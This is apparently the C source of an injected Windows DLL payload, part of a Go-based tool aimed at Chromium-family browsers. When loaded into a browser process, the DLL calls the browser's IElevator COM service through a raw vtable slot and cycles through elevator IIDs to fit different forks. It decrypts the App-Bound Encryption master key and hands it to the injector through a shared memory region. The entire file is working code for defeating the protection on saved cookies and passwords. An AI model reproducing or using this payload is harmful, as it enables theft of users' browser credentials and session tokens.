#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <objbase.h>
#include <oaidl.h>
#include <string.h>

#include "bootstrap.h"

// AbeElevator is the elevator identity the injector passes in, since only Go knows which channel a path belongs to.
typedef struct {
    GUID         clsid;
    GUID         iids[ABE_MAX_IIDS];
    unsigned int iidCount;
    unsigned int slot;
} AbeElevator;

typedef struct {
    HRESULT hr;      // last COM HRESULT (0 on success)
    DWORD   comErr;  // IElevator.DecryptData out DWORD (0 on success / non-COM paths)
    BYTE    errCode; // ABE_ERR_* (ABE_ERR_OK on success)
    BSTR    plain;   // 32-byte BSTR on success; NULL otherwise. Caller owns.
} extract_result;

static void DoExtractKey(const BootstrapParams *params);
static extract_result extract_key_inner(const BootstrapParams *params);
static void publish_key(BYTE *scratch, const BYTE *plain);
static void publish_error(BYTE *scratch, BYTE code, HRESULT hr, DWORD comErr, UINT keyLen);
static BOOL ParseElevator(const BYTE *blob, uintptr_t len, AbeElevator *out);
static BOOL IsIidMissing(HRESULT hr);
static HRESULT CallDecryptDataBySlot(IUnknown *pObj, unsigned int vtblIndex,
                                      const BSTR bstrEnc, BSTR *pOut, DWORD *pErr);

BOOL WINAPI DllMain(HINSTANCE hInstance, DWORD dwReason, LPVOID lpReserved)
{
    if (dwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hInstance);
        if (lpReserved != NULL) {
            DoExtractKey((const BootstrapParams *)lpReserved);
        }
    }
    return TRUE;
}

// DoExtractKey reports through the scratch region the Go injector reads: the key on success, else an ABE_ERR_* code.
static void DoExtractKey(const BootstrapParams *params)
{
    if (!params || !params->scratch_base) return;
    BYTE *scratch = (BYTE *)params->scratch_base;

    HRESULT initHr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    BOOL weInited = SUCCEEDED(initHr);

    extract_result r = extract_key_inner(params);

    if (r.errCode == ABE_ERR_OK && r.plain != NULL) {
        UINT keyLen = SysStringByteLen(r.plain);
        if (keyLen == BOOTSTRAP_KEY_LEN) {
            publish_key(scratch, (const BYTE *)r.plain);
        } else {
            publish_error(scratch, ABE_ERR_KEY_LEN, r.hr, r.comErr, keyLen);
        }
    } else {
        publish_error(scratch, r.errCode, r.hr, r.comErr, 0);
    }

    if (r.plain) {
        SecureZeroMemory(r.plain, SysStringByteLen(r.plain));
        SysFreeString(r.plain);
    }

    if (weInited) {
        CoUninitialize();
    }
}

static extract_result extract_key_inner(const BootstrapParams *params)
{
    extract_result r = {0, 0, ABE_ERR_OK, NULL};

    const BYTE *elevatorBlob = (const BYTE *)params->elevator;
    const BYTE *encKey = (const BYTE *)params->encrypted_key;
    if (!elevatorBlob || params->elevator_len == 0 ||
        !encKey || params->encrypted_key_len == 0 ||
        params->encrypted_key_len > (uintptr_t)0xFFFFFFFFu) {
        r.errCode = ABE_ERR_PARAMS;
        return r;
    }

    AbeElevator elevator;
    if (!ParseElevator(elevatorBlob, params->elevator_len, &elevator)) {
        r.errCode = ABE_ERR_ELEVATOR_PARSE;
        return r;
    }

    BSTR bstrEnc = SysAllocStringByteLen((LPCSTR)encKey, (UINT)params->encrypted_key_len);
    if (!bstrEnc) {
        r.errCode = ABE_ERR_BSTR_ALLOC;
        return r;
    }

    // Browsers deregister an elevator IID when they rotate it, so the newest that still answers wins.
    IUnknown *pObj = NULL;
    HRESULT hr = E_FAIL;
    HRESULT missingHr = E_NOINTERFACE;
    HRESULT otherHr = E_FAIL;
    BOOL hasOther = FALSE;
    for (unsigned int i = 0; i < elevator.iidCount && !pObj; ++i) {
        HRESULT attempt = CoCreateInstance(&elevator.clsid, NULL, CLSCTX_LOCAL_SERVER,
                                           &elevator.iids[i], (void **)&pObj);
        if (SUCCEEDED(attempt)) {
            hr = attempt;
            break;
        }
        pObj = NULL;
        if (IsIidMissing(attempt)) {
            missingHr = attempt;
        } else if (!hasOther) {
            otherHr = attempt;
            hasOther = TRUE;
        }
    }
    if (!pObj) {
        SysFreeString(bstrEnc);
        r.hr = hasOther ? otherHr : missingHr;
        r.errCode = ABE_ERR_COM_CREATE;
        return r;
    }

    hr = CoSetProxyBlanket(pObj,
                           RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                           COLE_DEFAULT_PRINCIPAL,
                           RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                           RPC_C_IMP_LEVEL_IMPERSONATE,
                           NULL, EOAC_DYNAMIC_CLOAKING);
    if (FAILED(hr)) {
        pObj->lpVtbl->Release(pObj);
        SysFreeString(bstrEnc);
        r.hr = hr;
        r.errCode = ABE_ERR_PROXY_BLANKET;
        return r;
    }

    BSTR bstrPlain = NULL;
    DWORD comErr = 0;
    hr = CallDecryptDataBySlot(pObj, elevator.slot, bstrEnc, &bstrPlain, &comErr);
    pObj->lpVtbl->Release(pObj);
    SysFreeString(bstrEnc);

    if (FAILED(hr) || bstrPlain == NULL) {
        r.hr = hr;
        r.comErr = comErr;
        r.errCode = ABE_ERR_DECRYPT_DATA;
        return r;
    }

    r.hr = hr;
    r.comErr = comErr;
    r.errCode = ABE_ERR_OK;
    r.plain = bstrPlain;
    return r;
}

static void publish_key(BYTE *scratch, const BYTE *plain)
{
    // Write key before status; Go reads key only after status == READY.
    for (UINT i = 0; i < BOOTSTRAP_KEY_LEN; ++i) {
        scratch[BOOTSTRAP_KEY_OFFSET + i] = plain[i];
    }
    MemoryBarrier();
    scratch[BOOTSTRAP_KEY_STATUS_OFFSET] = BOOTSTRAP_KEY_STATUS_READY;
}

static void publish_error(BYTE *scratch, BYTE code, HRESULT hr, DWORD comErr, UINT keyLen)
{
    *(volatile DWORD *)(scratch + BOOTSTRAP_ACTUAL_KEY_LEN_OFFSET) = (DWORD)keyLen;
    *(volatile BYTE  *)(scratch + BOOTSTRAP_EXTRACT_ERR_CODE_OFFSET) = code;
    *(volatile DWORD *)(scratch + BOOTSTRAP_HRESULT_OFFSET)          = (DWORD)hr;
    *(volatile DWORD *)(scratch + BOOTSTRAP_COMERR_OFFSET)           = comErr;
}

// ParseElevator reads the blob packElevator writes: slot, count, CLSID, IIDs, at the offsets bootstrap_layout.h fixes.
static BOOL ParseElevator(const BYTE *blob, uintptr_t len, AbeElevator *out)
{
    if (len < ABE_ELEVATOR_IIDS_OFFSET) {
        return FALSE;
    }
    unsigned int slot = blob[ABE_ELEVATOR_SLOT_OFFSET];
    unsigned int count = blob[ABE_ELEVATOR_COUNT_OFFSET];
    if (count == 0 || count > ABE_MAX_IIDS) {
        return FALSE;
    }
    if (len != (uintptr_t)ABE_ELEVATOR_IIDS_OFFSET + (uintptr_t)count * sizeof(GUID)) {
        return FALSE;
    }
    out->slot = slot;
    out->iidCount = count;
    memcpy(&out->clsid, blob + ABE_ELEVATOR_CLSID_OFFSET, sizeof(GUID));
    for (unsigned int i = 0; i < count; ++i) {
        memcpy(&out->iids[i], blob + ABE_ELEVATOR_IIDS_OFFSET + i * sizeof(GUID), sizeof(GUID));
    }
    return TRUE;
}

static BOOL IsIidMissing(HRESULT hr)
{
    return hr == E_NOINTERFACE || hr == REGDB_E_IIDNOTREG;
}

// CallDecryptDataBySlot calls through the vtable slot so the payload need not declare each fork's COM interface.
static HRESULT CallDecryptDataBySlot(IUnknown *pObj, unsigned int vtblIndex,
                                      const BSTR bstrEnc, BSTR *pOut, DWORD *pErr)
{
    typedef HRESULT(STDMETHODCALLTYPE *DecryptDataFn)(
        void *This, const BSTR, BSTR *, DWORD *);

    if (!pObj || vtblIndex == 0) {
        return E_INVALIDARG;
    }
    void **vtbl = (void **)pObj->lpVtbl;
    DecryptDataFn fn = (DecryptDataFn)vtbl[vtblIndex];
    if (!fn) {
        return E_POINTER;
    }
    return fn(pObj, bstrEnc, pOut, pErr);
}
